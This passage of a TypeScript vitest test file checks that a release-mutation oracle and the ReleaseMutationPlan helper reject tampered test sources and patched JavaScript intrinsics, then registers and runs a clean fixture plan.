    ].join("");
    expect(releaseTransactionExpectationIdentityProblems(shadowedDetectorMutation)).toContainEqual(
      "release transaction detector must have one top-level function declaration and no other runtime bindings, found top-level 1, other 1"
    );
    const reassignedDetectorMutation = [
      oracleSource.slice(0, matrixStartOffset),
      "    githubReleaseTransactionProblems = (_workflow: string): string[] => [];\n",
      oracleSource.slice(matrixStartOffset)
    ].join("");
    expect(releaseTransactionExpectationIdentityProblems(reassignedDetectorMutation)).toContainEqual(
      "release transaction detector binding must never be reassigned, found 1 write(s)"
    );
    const numericIdentityLoop = "    for (let mutationIndex = 0; mutationIndex < 69; mutationIndex++) {";
    expect(mutationMatchCount(oracleSource.slice(matrixBodyOffset), numericIdentityLoop)).toBe(1);
    const numericIdentityLoopOffset = oracleSource.indexOf(numericIdentityLoop, matrixBodyOffset);
    expect(numericIdentityLoopOffset).toBeGreaterThan(matrixBodyOffset);
    const iteratorIdentityLoopMutation = [
      oracleSource.slice(0, numericIdentityLoopOffset),
      "    for (const [mutationIndex, { mutant, expectedProblem }] of releaseTransactionMutationCases.entries()) {",
      oracleSource.slice(numericIdentityLoopOffset + numericIdentityLoop.length)
    ].join("");
    expect(releaseTransactionExpectationIdentityProblems(iteratorIdentityLoopMutation)).toContainEqual(
      "release transaction mutation cases expected one direct exact assertion loop, found 0"
    );
    const exactIdentityAssertion = ").toContain(expectedProblem);";
    expect(mutationMatchCount(oracleSource.slice(matrixBodyOffset), exactIdentityAssertion)).toBe(1);
    const exactIdentityAssertionOffset = oracleSource.indexOf(exactIdentityAssertion, matrixBodyOffset);
    expect(exactIdentityAssertionOffset).toBeGreaterThan(matrixBodyOffset);
    const genericIdentityAssertionMutation = [
      oracleSource.slice(0, exactIdentityAssertionOffset),
      ").not.toEqual([]);",
      oracleSource.slice(exactIdentityAssertionOffset + exactIdentityAssertion.length)
    ].join("");
    expect(releaseTransactionExpectationIdentityProblems(genericIdentityAssertionMutation)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/must select an exact problem identity/),
        expect.stringMatching(/require one direct fixed numeric loop/)
      ])
    );
    const multiTriggerMutationNeedle = 'awk -v heading="## [$VERSION] — "';
    const multiTriggerMutationOffset = oracleSource.indexOf(multiTriggerMutationNeedle, matrixBodyOffset);
    expect(multiTriggerMutationOffset).toBeGreaterThan(matrixBodyOffset);
    const titleProblemLiteral = '"every release snapshot must bind the exact canonical title and CHANGELOG body"';
    const snapshotProblemLiteral =
      '"GitHub Release transaction must execute only one exact hash-pinned in-memory script snapshot"';
    const multiTriggerExpectationOffset = oracleSource.indexOf(titleProblemLiteral, multiTriggerMutationOffset);
    const nextMutationCaseOffset = oracleSource.indexOf("\n      },\n      {", multiTriggerMutationOffset);
    expect(multiTriggerExpectationOffset).toBeGreaterThan(multiTriggerMutationOffset);
    expect(nextMutationCaseOffset).toBeGreaterThan(multiTriggerExpectationOffset);
    const borrowedIdentityMutation = [
      oracleSource.slice(0, multiTriggerExpectationOffset),
      snapshotProblemLiteral,
      oracleSource.slice(multiTriggerExpectationOffset + titleProblemLiteral.length)
    ].join("");
    expect(releaseTransactionExpectationIdentityProblems(borrowedIdentityMutation)).toContainEqual(
      "release transaction mutation case 30 must select its exact literal problem identity"
    );
    const expectedProblemProperty = "        expectedProblem:";
    const expectedProblemPropertyOffset = oracleSource.indexOf(expectedProblemProperty, matrixBodyOffset);
    expect(expectedProblemPropertyOffset).toBeGreaterThan(matrixBodyOffset);
    const computedExpectedProblemMutation = [
      oracleSource.slice(0, expectedProblemPropertyOffset),
      '        ["expectedProblem"]:',
      oracleSource.slice(expectedProblemPropertyOffset + expectedProblemProperty.length)
    ].join("");
    expect(releaseTransactionExpectationIdentityProblems(computedExpectedProblemMutation)).toContainEqual(
      "release transaction mutation case 1 must select its exact literal problem identity"
    );
    const suiteStart = `describe("${RELEASE_MUTATION_MATRIX_SUITE_TITLE}", () => {`;
    const suiteStartOffset = oracleSource.indexOf(suiteStart);
    expect(suiteStartOffset).toBeGreaterThan(0);
    const vitestImport = 'import { describe, expect, it } from "vitest";';
    const vitestImportOffset = oracleSource.indexOf(vitestImport);
    expect(vitestImportOffset).toBeGreaterThan(0);
    const aliasedVitestImportMutation = [
      oracleSource.slice(0, vitestImportOffset),
      'import { describe as it, expect, it as describe } from "vitest";',
      oracleSource.slice(vitestImportOffset + vitestImport.length)
    ].join("");
    expect(releaseMutationInventoryProblems(aliasedVitestImportMutation)).toContainEqual(
      expect.stringMatching(
        /must bind describe\/expect\/it to one exact unaliased vitest import with no runtime shadows/
      )
    );
    const aliasedExpectImportMutation = [
      oracleSource.slice(0, vitestImportOffset),
      'import { describe, expect as assert, it } from "vitest";',
      oracleSource.slice(vitestImportOffset + vitestImport.length)
    ].join("");
    expect(releaseMutationInventoryProblems(aliasedExpectImportMutation)).toContainEqual(
      expect.stringMatching(
        /must bind describe\/expect\/it to one exact unaliased vitest import with no runtime shadows/
      )
    );
    const additiveProtectedImportAliases = [
      oracleSource.slice(0, vitestImportOffset + vitestImport.length),
      '\nimport { expect as mutateExpect } from "vitest";\n' +
        'import { ReleaseMutationPlan as PlanAlias } from "./release-mutation-plan.js";',
      oracleSource.slice(vitestImportOffset + vitestImport.length)
    ].join("");
    expect(releaseMutationInventoryProblems(additiveProtectedImportAliases)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/must bind describe\/expect\/it to one exact unaliased vitest import/),
        expect.stringMatching(/must bind ReleaseMutationPlan to one exact unaliased test-support import/)
      ])
    );
    const additiveProtectedNamespaceImports = [
      oracleSource.slice(0, vitestImportOffset + vitestImport.length),
      '\nimport * as hiddenVitest from "vitest";\n' + 'import * as hiddenPlan from "./release-mutation-plan.js";',
      oracleSource.slice(vitestImportOffset + vitestImport.length)
    ].join("");
    expect(releaseMutationInventoryProblems(additiveProtectedNamespaceImports)).toEqual(
      expect.arrayContaining([
        expect.stringMatching(/must bind describe\/expect\/it to one exact unaliased vitest import/),
        expect.stringMatching(/must bind ReleaseMutationPlan to one exact unaliased test-support import/)
      ])
    );
    const additiveVitestMockImport = [
      oracleSource.slice(0, vitestImportOffset + vitestImport.length),
      '\nimport { vi } from "vitest";\nvi.mock("./release-mutation-plan.js", () => ({}));',
      oracleSource.slice(vitestImportOffset + vitestImport.length)
    ].join("");
    expect(releaseMutationInventoryProblems(additiveVitestMockImport)).toContain(
      "release mutation matrix requires one exact describe/expect/it vitest import declaration and no other vitest imports; found exact 1, other 1"
    );
    const releasePlanImport = 'import { ReleaseMutationPlan } from "./release-mutation-plan.js";';
    const releasePlanImportOffset = oracleSource.indexOf(releasePlanImport);
    expect(releasePlanImportOffset).toBeGreaterThan(0);
    const aliasedReleasePlanImport = [
      oracleSource.slice(0, releasePlanImportOffset),
      'import { ReleaseMutationPlan as AliasedPlan } from "./release-mutation-plan.js";',
      oracleSource.slice(releasePlanImportOffset + releasePlanImport.length)
    ].join("");
    expect(releaseMutationInventoryProblems(aliasedReleasePlanImport)).toContainEqual(
      expect.stringMatching(/must bind ReleaseMutationPlan to one exact unaliased test-support import/)
    );
    const shadowedItBindingMutation = [
      oracleSource.slice(0, suiteStartOffset + suiteStart.length),
      "\n  const it = (_name: string, _callback: () => void, _timeout?: number): void => undefined;",
      oracleSource.slice(suiteStartOffset + suiteStart.length)
    ].join("");
    expect(releaseMutationInventoryProblems(shadowedItBindingMutation)).toContainEqual(
      expect.stringMatching(
        /must bind describe\/expect\/it to one exact unaliased vitest import with no runtime shadows/
      )
    );
    const shadowedExpectBindingMutation = [
      oracleSource.slice(0, suiteStartOffset + suiteStart.length),
      "\n  const expect = (_value: unknown) => ({ toBe: () => undefined, toEqual: () => undefined });",
      oracleSource.slice(suiteStartOffset + suiteStart.length)
    ].join("");
    expect(releaseMutationInventoryProblems(shadowedExpectBindingMutation)).toContainEqual(
      expect.stringMatching(
        /must bind describe\/expect\/it to one exact unaliased vitest import with no runtime shadows/
      )
    );
    const shadowedReleasePlanBinding = [
      oracleSource.slice(0, suiteStartOffset + suiteStart.length),
      "\n  const ReleaseMutationPlan = class {};",
      oracleSource.slice(suiteStartOffset + suiteStart.length)
    ].join("");
    expect(releaseMutationInventoryProblems(shadowedReleasePlanBinding)).toContainEqual(
      expect.stringMatching(/must bind ReleaseMutationPlan to one exact unaliased test-support import/)
    );
    const mutableReleasePlanPrototype = [
      oracleSource.slice(0, suiteStartOffset),
      '\nReflect.set(ReleaseMutationPlan.prototype, "seal", () => []);\n',
      oracleSource.slice(suiteStartOffset)
    ].join("");
    expect(releaseMutationInventoryProblems(mutableReleasePlanPrototype)).toContainEqual(
      expect.stringMatching(
        /ReleaseMutationPlan may only be one direct constructor, a type reference, or the exact ExplosiveDiagnosticsPlan heritage use/
      )
    );
    const extraReleasePlanHeritage = [
      oracleSource.slice(0, suiteStartOffset + suiteStart.length),
      "\n  class AlternateDiagnosticsPlan extends ReleaseMutationPlan {}",
      oracleSource.slice(suiteStartOffset + suiteStart.length)
    ].join("");
    expect(releaseMutationInventoryProblems(extraReleasePlanHeritage)).toContainEqual(
      expect.stringMatching(/may only be one direct constructor, a type reference, or the exact/)
    );
    const skippedSuiteMutation = [
      oracleSource.slice(0, suiteStartOffset),
      "describe.skip(",
      oracleSource.slice(suiteStartOffset + "describe(".length)
    ].join("");
    expect(releaseMutationInventoryProblems(skippedSuiteMutation)).toContain(
      "release mutation matrix must be one direct unskipped top-level describe/it registration with zero-argument block callbacks and the exact 330_000ms timeout"
    );
    const outerReturnMutation = [
      oracleSource.slice(0, suiteStartOffset + suiteStart.length),
      "\n  return;",
      oracleSource.slice(suiteStartOffset + suiteStart.length)
    ].join("");
    expect(releaseMutationInventoryProblems(outerReturnMutation)).toContainEqual(
      expect.stringMatching(/suite callback must not return before matrix registration/)
    );
    const matrixRegistrationStart = `  it("${RELEASE_MUTATION_MATRIX_TEST_TITLE}", () => {`;
    const matrixRegistrationOffset = oracleSource.indexOf(matrixRegistrationStart);
    expect(matrixRegistrationOffset).toBeGreaterThan(suiteStartOffset);
    const conditionalRegistrationMutation = [
      oracleSource.slice(0, matrixRegistrationOffset),
      "  false && it(",
      oracleSource.slice(matrixRegistrationOffset + "  it(".length)
    ].join("");
    expect(releaseMutationInventoryProblems(conditionalRegistrationMutation)).toContain(
      "release mutation matrix must be one direct unskipped top-level describe/it registration with zero-argument block callbacks and the exact 330_000ms timeout"
    );
    const contextSkipMutation = [
      oracleSource.slice(0, matrixRegistrationOffset),
      `  it("${RELEASE_MUTATION_MATRIX_TEST_TITLE}", (ctx) => { ctx.skip();`,
      oracleSource.slice(matrixRegistrationOffset + matrixRegistrationStart.length)
    ].join("");
    expect(releaseMutationInventoryProblems(contextSkipMutation)).toContain(
      "release mutation matrix must be one direct unskipped top-level describe/it registration with zero-argument block callbacks and the exact 330_000ms timeout"
    );
    const matrixTimeoutOffset = oracleSource.lastIndexOf("  }, 330_000);");
    expect(matrixTimeoutOffset).toBeGreaterThan(matrixRegistrationOffset);
    const loweredMatrixTimeoutMutation = [
      oracleSource.slice(0, matrixTimeoutOffset),
      "  }, 240_000);",
      oracleSource.slice(matrixTimeoutOffset + "  }, 330_000);".length)
    ].join("");
    expect(releaseMutationInventoryProblems(loweredMatrixTimeoutMutation)).toContain(
      "release mutation matrix must be one direct unskipped top-level describe/it registration with zero-argument block callbacks and the exact 330_000ms timeout"
    );
    const extraProjectMutation = [
      oracleSource.slice(0, matrixBodyOffset),
      '\n    void replaceExactly("inventory", "inventory", "mutant");',
      oracleSource.slice(matrixBodyOffset)
    ].join("");
    expect(releaseMutationInventoryProblems(extraProjectMutation)).toContain(
      "release mutation hybrid inventory expected 310 first / 20 all, found 311 first / 20 all (legacy 311/20; declarative 0/0; cases 0)"
    );
    const outsideMutation = `${oracleSource}\nvoid replaceAllExactly("inventory", "inventory", "mutant");\n`;
    expect(releaseMutationInventoryProblems(outsideMutation)).toContain(
      "release mutation helpers outside the reviewed matrix/self-control callback: 1"
    );
    const firstProjectCallOffset = oracleSource.indexOf("replaceExactly(", matrixBodyOffset);
    expect(firstProjectCallOffset).toBeGreaterThan(matrixBodyOffset);
    const projectModeDrift = [
      oracleSource.slice(0, firstProjectCallOffset),
      "replaceAllExactly(",
      oracleSource.slice(firstProjectCallOffset + "replaceExactly(".length)
    ].join("");
    expect(releaseMutationInventoryProblems(projectModeDrift)).toContain(
      "release mutation hybrid inventory expected 310 first / 20 all, found 309 first / 21 all (legacy 309/21; declarative 0/0; cases 0)"
    );
    const legacyFreeMatrix = [
      oracleSource.slice(0, matrixBodyOffset),
      oracleSource
        .slice(matrixBodyOffset)
        .split("replaceAllExactly(")
        .join("legacyMigratedAllExactly(")
        .split("replaceExactly(")
        .join("legacyMigratedExactly(")
    ].join("");
    expect(releaseMutationInventoryProblems(legacyFreeMatrix)).toContain(
      "release mutation hybrid inventory expected 310 first / 20 all, found 0 first / 0 all (legacy 0/0; declarative 0/0; cases 0)"
    );
    const earlyReturnMutation = [
      oracleSource.slice(0, matrixBodyOffset),
      "\n    return;",
      oracleSource.slice(matrixBodyOffset)
    ].join("");
    expect(releaseMutationInventoryProblems(earlyReturnMutation)).toContainEqual(
      expect.stringMatching(/matrix callback must not return before all explicit cases execute/)
    );
    const earlyReturnBeforeMatrix = [
      oracleSource.slice(0, matrixStartOffset),
      "    return;\n",
      oracleSource.slice(matrixStartOffset)
    ].join("");
    expect(releaseMutationInventoryProblems(earlyReturnBeforeMatrix)).toContainEqual(
      expect.stringMatching(/matrix callback must not return before all explicit cases execute/)
    );
    const aliasedMutationHelper = `${oracleSource}\nconst mutationAlias = replaceExactly;\n`;
    expect(releaseMutationInventoryProblems(aliasedMutationHelper)).toEqual([
      expect.stringMatching(/replaceExactly must be a direct call to its sole top-level definition/)
    ]);
    const parenthesizedMutationHelper = `${oracleSource}\nvoid (replaceExactly)("a", "a", "b");\n`;
    expect(releaseMutationInventoryProblems(parenthesizedMutationHelper)).toEqual([
      expect.stringMatching(/replaceExactly must be a direct call to its sole top-level definition/)
    ]);
    const shadowedMutationHelper = `${oracleSource}\nfunction replaceExactly(): string { return "shadow"; }\n`;
    expect(releaseMutationInventoryProblems(shadowedMutationHelper)).toContain(
      "release mutation helper definitions expected 1 first / 1 all, found 2 first / 1 all"
    );

    type FixtureMutationInput = Parameters<ReleaseMutationPlan["registerMutation"]>[1];
    const registerFixtureMutation = (plan: ReleaseMutationPlan, id: string, registration: FixtureMutationInput) =>
      plan.registerMutation(id, registration);

    const emptyPlan = new ReleaseMutationPlan();
    expect(emptyPlan.seal()).toEqual([
      "[inventory.empty] plan: plan must register at least one mutation",
      "[source.none] plan: plan must register at least one canonical source",
      "[case.none] plan: plan must register at least one closed case"
    ]);
    expect(emptyPlan.phase).toBe("rejected");
    expect(emptyPlan.caseExecutions).toBe(0);
    expect(() => emptyPlan.execute()).toThrow(/requires sealed state; found rejected/);
    expect(() => emptyPlan.registerSource("fixture.late", "late")).toThrow(/entered rejected state/);

    const ambientObjectSeal = Object.seal;
    const ambientObjectFreeze = Object.freeze;
    let ambientSealCalls = 0;
    let ambientFreezeCalls = 0;
    let sealPatchApplied = false;
    let freezePatchApplied = false;
    let sealPatchRestored = false;
    let freezePatchRestored = false;
    let intrinsicPlanSealed = false;
    let intrinsicHandleFrozen = false;
    try {
      sealPatchApplied = Reflect.set(Object, "seal", (value: object) => {
        ambientSealCalls++;
        return value;
      });
      freezePatchApplied = Reflect.set(Object, "freeze", (value: object) => {
        ambientFreezeCalls++;
        return value;
      });
      const intrinsicPlan = new ReleaseMutationPlan();
      const intrinsicHandle = intrinsicPlan.registerSource("fixture.intrinsic", "alpha");
      intrinsicPlanSealed = Object.isSealed(intrinsicPlan);
      intrinsicHandleFrozen = Object.isFrozen(intrinsicHandle);
    } finally {
      sealPatchRestored = Reflect.set(Object, "seal", ambientObjectSeal);
      freezePatchRestored = Reflect.set(Object, "freeze", ambientObjectFreeze);
    }
    expect(sealPatchApplied).toBe(true);
    expect(freezePatchApplied).toBe(true);
    expect(sealPatchRestored).toBe(true);
    expect(freezePatchRestored).toBe(true);
    expect(ambientSealCalls).toBe(0);
    expect(ambientFreezeCalls).toBe(0);
    expect(intrinsicPlanSealed).toBe(true);
    expect(intrinsicHandleFrozen).toBe(true);

    const ambientArrayPush = Array.prototype.push;
    let ambientPushCalls = 0;
    let pushPatchApplied = false;
    let pushPatchRestored = false;
    let intrinsicPushProblems: readonly string[] | null = null;
    let intrinsicPushPhase: string | null = null;
    let intrinsicPushCaseExecutions = -1;
    let intrinsicPushExpectationExecutions = -1;
    try {
      pushPatchApplied = Reflect.set(Array.prototype, "push", () => {
        ambientPushCalls++;
        throw new Error("ambient Array.prototype.push reached");
      });
      const intrinsicPushPlan = new ReleaseMutationPlan({
        total: 1,
        first: 1,
        all: 0,
        cases: 1,
        expectations: 1,
        roots: 1,
        dependencyOnly: 0
      });
      const intrinsicPushSource = intrinsicPushPlan.registerSource("fixture.intrinsic-push", "alpha");
      const intrinsicPushRoot = registerFixtureMutation(intrinsicPushPlan, "mutation.intrinsic-push", {
        mode: "first",
        source: intrinsicPushSource,
        needle: "alpha",
        replacement: "omega",
        expectedOccurrences: 1,
        witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
      });
      intrinsicPushPlan.registerCase({
        id: "case.intrinsic-push",
        root: intrinsicPushRoot,
        checks: [
          {
            invoke: { kind: "fixture.text", baseline: intrinsicPushSource, mutant: intrinsicPushRoot },
            expectation: { id: "expectation.intrinsic-push", kind: "equal", value: "omega" }
          }
        ]
      });
      intrinsicPushProblems = intrinsicPushPlan.seal();
      intrinsicPushPlan.execute();
      intrinsicPushPhase = intrinsicPushPlan.phase;
      intrinsicPushCaseExecutions = intrinsicPushPlan.caseExecutions;
      intrinsicPushExpectationExecutions = intrinsicPushPlan.expectationExecutions;
    } finally {
      pushPatchRestored = Reflect.set(Array.prototype, "push", ambientArrayPush);
    }
    expect(pushPatchApplied).toBe(true);
    expect(pushPatchRestored).toBe(true);
    expect(ambientPushCalls).toBe(0);
    expect(intrinsicPushProblems).toEqual([]);
    expect(intrinsicPushPhase).toBe("executed");
    expect(intrinsicPushCaseExecutions).toBe(1);
    expect(intrinsicPushExpectationExecutions).toBe(1);

    const ambientArrayIterator = Array.prototype[Symbol.iterator];
    let iteratorPatchApplied = false;
    let iteratorPatchRestored = false;
    let iteratorDriftMessage = "";
    try {
      iteratorPatchApplied = Reflect.set(Array.prototype, Symbol.iterator, function (this: unknown[]) {
        return Reflect.apply(ambientArrayIterator, this, []) as ArrayIterator<unknown>;
      });
      try {
        void new ReleaseMutationPlan();
      } catch (error) {
        iteratorDriftMessage = error instanceof Error ? error.message : String(error);
      }
    } finally {
      iteratorPatchRestored = Reflect.set(Array.prototype, Symbol.iterator, ambientArrayIterator);
    }
    expect(iteratorPatchApplied).toBe(true);
    expect(iteratorPatchRestored).toBe(true);
    expect(iteratorDriftMessage).toBe("release mutation ambient intrinsic drift");

    const ambientErrorConstructor = Error;
    const observeAmbientIntrinsicDrift = (
      owner: object,
      key: PropertyKey,
      replacement: unknown
    ): { readonly message: string; readonly restored: boolean } => {
      const descriptor = Object.getOwnPropertyDescriptor(owner, key);
      if (descriptor === undefined) throw new ambientErrorConstructor("missing intrinsic descriptor control");
      let message = "";
      let restored = false;
      try {
        Object.defineProperty(owner, key, {
          configurable: descriptor.configurable,
          enumerable: descriptor.enumerable,
          value: replacement,
          writable: true
        });
        try {
          void new ReleaseMutationPlan();
        } catch (error) {
          message = error instanceof ambientErrorConstructor ? error.message : String(error);
        }
      } finally {
        Object.defineProperty(owner, key, descriptor);
        restored = true;
      }
      return { message, restored };
    };
    const arrayIteratorPrototypeControl = Object.getPrototypeOf([][Symbol.iterator]()) as object;
    const mapIteratorPrototypeControl = Object.getPrototypeOf(new Map().keys()) as object;
    const setIteratorPrototypeControl = Object.getPrototypeOf(new Set().keys()) as object;
    const sharedIteratorPrototypeControl = Object.getPrototypeOf(arrayIteratorPrototypeControl) as object;
    const regExpExecDrift = observeAmbientIntrinsicDrift(RegExp.prototype, "exec", () => null);
    const arrayConstructorDrift = observeAmbientIntrinsicDrift(Array.prototype, "constructor", () => []);
    const arraySpeciesDrift = observeAmbientIntrinsicDrift(Array, Symbol.species, {});
    const arrayNextDrift = observeAmbientIntrinsicDrift(arrayIteratorPrototypeControl, "next", () => ({
      done: true,
      value: undefined
    }));
    const mapNextDrift = observeAmbientIntrinsicDrift(mapIteratorPrototypeControl, "next", () => ({
      done: true,
      value: undefined
    }));
    const setNextDrift = observeAmbientIntrinsicDrift(setIteratorPrototypeControl, "next", () => ({
      done: true,
      value: undefined
    }));
    const sharedIteratorDrift = observeAmbientIntrinsicDrift(
      sharedIteratorPrototypeControl,
      Symbol.iterator,
      function (this: object) {
        return this;
      }
    );
    const numberConstructorDrift = observeAmbientIntrinsicDrift(globalThis, "Number", () => 0);
    const errorConstructorDrift = observeAmbientIntrinsicDrift(globalThis, "Error", () => ({ message: "forged" }));
    for (const drift of [
      regExpExecDrift,
      arrayConstructorDrift,
      arraySpeciesDrift,
      arrayNextDrift,
      mapNextDrift,
      setNextDrift,
      sharedIteratorDrift,
      numberConstructorDrift,
      errorConstructorDrift
    ]) {
      expect(drift.message).toBe("release mutation ambient intrinsic drift");
      expect(drift.restored).toBe(true);
    }

    const ambientArrayMapDescriptor = Object.getOwnPropertyDescriptor(Array.prototype, "map");
    if (ambientArrayMapDescriptor === undefined || !("value" in ambientArrayMapDescriptor)) {
      throw new ambientErrorConstructor("missing Array.prototype.map descriptor control");
    }
    let accessorGetterCalls = 0;
    let accessorDriftMessage = "";
    let accessorRestored = false;
    try {
      Object.defineProperty(Array.prototype, "map", {
        configurable: ambientArrayMapDescriptor.configurable,
        enumerable: ambientArrayMapDescriptor.enumerable,
        get: () => {
          accessorGetterCalls++;
          return ambientArrayMapDescriptor.value;
        }
      });
      try {
        void new ReleaseMutationPlan();
      } catch (error) {
        accessorDriftMessage = error instanceof ambientErrorConstructor ? error.message : String(error);
      }
    } finally {
      Object.defineProperty(Array.prototype, "map", ambientArrayMapDescriptor);
      accessorRestored = true;
    }
    expect(accessorDriftMessage).toBe("release mutation ambient intrinsic drift");
    expect(accessorGetterCalls).toBe(0);
    expect(accessorRestored).toBe(true);

    const ambientArrayIteratorParent = Object.getPrototypeOf(arrayIteratorPrototypeControl);
    let iteratorPrototypeDriftMessage = "";
    let iteratorPrototypeRestored = false;
    try {
      Object.setPrototypeOf(arrayIteratorPrototypeControl, {});
      try {
        void new ReleaseMutationPlan();
      } catch (error) {
        iteratorPrototypeDriftMessage = error instanceof ambientErrorConstructor ? error.message : String(error);
      }
    } finally {
      Object.setPrototypeOf(arrayIteratorPrototypeControl, ambientArrayIteratorParent);
      iteratorPrototypeRestored = true;
    }
    expect(iteratorPrototypeDriftMessage).toBe("release mutation ambient intrinsic drift");
    expect(iteratorPrototypeRestored).toBe(true);

    const cleanPlan = new ReleaseMutationPlan({
      total: 7,
      first: 5,
      all: 2,
      cases: 6,
      expectations: 10,
      roots: 6,
      dependencyOnly: 1
    });
    const cleanPlanPrototype = Object.getPrototypeOf(cleanPlan) as object;
    expect(Object.isFrozen(cleanPlan.constructor)).toBe(true);
    expect(Object.isFrozen(cleanPlanPrototype)).toBe(true);
    expect(Object.isSealed(cleanPlan)).toBe(true);
    expect(Reflect.ownKeys(cleanPlan)).toEqual([]);
    expect(Reflect.get(cleanPlanPrototype, "executePreparedCasesThrough")).toBeUndefined();
    expect(Reflect.get(cleanPlanPrototype, "validateCases")).toBeUndefined();
    expect(Reflect.set(cleanPlanPrototype, "seal", () => [])).toBe(false);
    expect(Reflect.set(cleanPlan, "execute", () => undefined)).toBe(false);
    expect(Reflect.setPrototypeOf(cleanPlan, {})).toBe(false);
    const cleanSource = cleanPlan.registerSource("fixture.clean", "alpha alpha\nbeta\n");
    const replacementSource = cleanPlan.registerSource("fixture.replacement", "seed");
    const replacementTarget = cleanPlan.registerSource("fixture.replacement-target", "slot");
    const literalSource = cleanPlan.registerSource("fixture.literal", "alpha");
    const allLiteralSource = cleanPlan.registerSource("fixture.literal-all", "a-a");
    const throwSource = cleanPlan.registerSource("fixture.throw", "alpha");
    expect(Object.isFrozen(cleanSource)).toBe(true);
    expect(Reflect.ownKeys(cleanSource)).toEqual([]);

    const cleanFirst = registerFixtureMutation(cleanPlan, "mutation.clean-first", {
      mode: "first",
      source: cleanSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 2,
      witness: { kind: "token", anchor: "alpha", before: 2, after: 1 }
    });
    const cleanAll = registerFixtureMutation(cleanPlan, "mutation.clean-all", {
      mode: "all",
      source: cleanFirst,
      needle: "alpha",
      replacement: "delta",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });
    const replacementValue = registerFixtureMutation(cleanPlan, "mutation.replacement-value", {
      mode: "first",
      source: replacementSource,
      needle: "seed",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "seed", before: 1, after: 0 }
    });
    const replacementRoot = registerFixtureMutation(cleanPlan, "mutation.replacement-root", {
      mode: "first",
      source: replacementTarget,
      needle: "slot",
      replacement: replacementValue,
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "slot", before: 1, after: 0 }
    });
    const literalRoot = registerFixtureMutation(cleanPlan, "mutation.literal-first", {
      mode: "first",
      source: literalSource,
      needle: "alpha",
      replacement: "$&|$$|$1",
      expectedOccurrences: 1,
      witness: { kind: "line", anchor: "alpha|$|$1", before: 0, after: 1 }
    });
    const allLiteralRoot = registerFixtureMutation(cleanPlan, "mutation.literal-all", {
      mode: "all",
      source: allLiteralSource,
      needle: "a",
      replacement: "$$",
      expectedOccurrences: 2,
      witness: { kind: "line", anchor: "$-$", before: 0, after: 1 }
    });
    const throwRoot = registerFixtureMutation(cleanPlan, "mutation.throw", {
      mode: "first",
      source: throwSource,
      needle: "alpha",
      replacement: "omega",
      expectedOccurrences: 1,
      witness: { kind: "token", anchor: "alpha", before: 1, after: 0 }
    });

    cleanPlan.registerCase({
      id: "case.clean-first",
      root: cleanFirst,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: cleanSource, mutant: cleanFirst },
          expectation: { id: "expectation.clean-first-equal", kind: "equal", value: "omega alpha\nbeta\n" }
        },
        {
          invoke: { kind: "fixture.text", baseline: cleanSource, mutant: cleanFirst },
          expectation: {
            id: "expectation.clean-first-not-equal",
            kind: "not-equal",
            value: "alpha alpha\nbeta\n"
          }
        },
        {
          invoke: { kind: "fixture.text", baseline: cleanSource, mutant: cleanFirst },
          expectation: { id: "expectation.clean-first-regex", kind: "regex", regex: "fixture.omega-token" }
        }
      ]
    });
    cleanPlan.registerCase({
      id: "case.clean-all",
      root: cleanAll,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: cleanFirst, mutant: cleanAll },
          expectation: { id: "expectation.clean-all", kind: "equal", value: "omega delta\nbeta\n" }
        }
      ]
    });
    cleanPlan.registerCase({
      id: "case.replacement-root",
      root: replacementRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: replacementTarget, mutant: replacementRoot },
          expectation: { id: "expectation.replacement-root", kind: "equal", value: "omega" }
        }
      ]
    });
    cleanPlan.registerCase({
      id: "case.literal-first",
      root: literalRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: literalSource, mutant: literalRoot },
          expectation: { id: "expectation.literal-first", kind: "equal", value: "alpha|$|$1" }
        }
      ]
    });
    cleanPlan.registerCase({
      id: "case.literal-all",
      root: allLiteralRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: allLiteralSource, mutant: allLiteralRoot },
          expectation: { id: "expectation.literal-all", kind: "equal", value: "$-$" }
        }
      ]
    });
    cleanPlan.registerCase({
      id: "case.throw",
      root: throwRoot,
      checks: [
        {
          invoke: { kind: "fixture.text", baseline: throwSource, mutant: throwRoot },
          expectation: { id: "expectation.throw-text", kind: "equal", value: "omega" }
        },
        {
          invoke: {
            kind: "fixture.throw",
            baseline: throwSource,
            mutant: throwRoot,
            message: "synthetic omega rejection"
          },
          expectation: {
            id: "expectation.throw-problem",
            kind: "problem",
            problem: "fixture.mutant-threw"
          }
        },
        {
          invoke: {
            kind: "fixture.throw",
            baseline: throwSource,
            mutant: throwRoot,
            message: "second synthetic omega rejection"
          },
          expectation: {
            id: "expectation.throw-problem-second-probe",
            kind: "problem",
            problem: "fixture.mutant-threw"
          }
        }
      ]
    });
    expect(cleanPlan.caseExecutions).toBe(0);
    expect(cleanPlan.expectationExecutions).toBe(0);
    expect(cleanPlan.seal()).toEqual([]);
    expect(cleanPlan.phase).toBe("sealed");
    expect(cleanPlan.diagnostics).toEqual([]);
    expect(() => cleanPlan.registerSource("fixture.after-seal", "late")).toThrow(/entered sealed state/);
    cleanPlan.execute();
    expect(cleanPlan.phase).toBe("executed");
    expect(cleanPlan.caseExecutions).toBe(6);
    expect(cleanPlan.expectationExecutions).toBe(10);
    expect(() => cleanPlan.execute()).toThrow(/requires sealed state; found executed/);

    type RegistryFixtureExpectation = Parameters<
      ReleaseMutationPlan["registerCase"]
    >[0]["checks"][number]["expectation"];
    const createRegistryEvaluatorPlan = (
      expectation: RegistryFixtureExpectation = {
        id: "expectation.registry-evaluator",
        kind: "problem",
        problem: RELEASE_MUTATION_REGISTRY_PROBLEM
      },
      invocationKind: "registry.evaluator" | "fixture.throw" = "registry.evaluator"
    ): ReleaseMutationPlan => {
      const registryFixturePlan = new ReleaseMutationPlan({
        total: 1,
        first: 1,
        all: 0,
        cases: 1,
        expectations: 1,
        roots: 1,
        dependencyOnly: 0
      });
      const registryFixtureSource = registryFixturePlan.registerSource("fixture.registry-evaluator", "registry-clean");
